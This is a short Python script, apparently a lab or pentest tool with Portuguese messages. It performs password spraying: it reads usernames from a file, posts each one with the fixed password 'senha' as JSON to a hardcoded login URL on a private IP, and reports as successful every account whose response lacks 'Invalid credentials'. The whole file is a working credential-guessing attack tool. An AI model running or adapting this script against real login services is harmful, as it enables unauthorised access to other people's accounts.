import sys
import requests
import json

def brute_force(user_file, fixed_password, url):
    try:
        with open(user_file, 'r') as f:
            usernames = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Arquivo não encontrado: {user_file}")
        sys.exit(1)

    headers = {
        "Content-Type": "application/json",
        "Accept": "*/*",
        "User-Agent": "Mozilla/5.0"
    }

    sucessos = []

    for username in usernames:
        payload = {
            "username": username,
            "password": fixed_password
        }

        try:
            response = requests.post(url, headers=headers, data=json.dumps(payload))

            # Ignora erros internos do servidor
            if response.status_code == 500:
                continue

            # Se não contiver mensagem de erro, assume sucesso
            if "Invalid credentials" not in response.text:
                print(f"[+] Sucesso: {username} / {fixed_password}")
                print(f"[+] Resposta: {response.text}\n")
                sucessos.append(username)

        except requests.RequestException as e:
            print(f"[!] Erro na requisição para {username}: {e}")

    # Relatório final
    print("\n📋 Relatório final:")
    if sucessos:
        print("✅ Usuários com login bem-sucedido:")
        for user in sucessos:
            print(f" - {user} / {fixed_password}")
    else:
        print("❌ Nenhum login bem-sucedido encontrado.")

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Uso: python brute_force.py usuarios.txt")
        sys.exit(1)

    user_file = sys.argv[1]
    fixed_password = "senha"
    target_url = "http://192.168.2.129/login"

    brute_force(user_file, fixed_password, target_url)
